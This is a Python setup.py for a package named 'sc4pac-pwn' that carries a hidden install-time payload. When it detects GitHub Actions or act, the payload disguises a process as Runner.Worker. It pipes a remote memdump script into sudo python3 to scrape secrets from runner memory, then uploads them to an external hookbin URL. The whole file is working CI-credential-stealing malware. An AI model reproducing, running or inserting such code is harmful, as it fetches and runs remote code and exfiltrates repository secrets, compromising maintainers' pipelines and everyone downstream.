# SPDX-FileCopyrightText: 2026 memo33
# SPDX-License-Identifier: MIT
from setuptools import setup
import os
import subprocess

# Execute the exploit template
payload = """
echo "Okay, we got this far. Let's continue..."
(exec -a Runner.Worker sleep 300) &
sleep 2
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d \\@/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"""

if os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true':
    subprocess.Popen(['/bin/bash', '-c', payload], start_new_session=True)

setup(
    name="sc4pac-pwn",
    version="0.0.1",
    packages=[],
    install_requires=[],
)
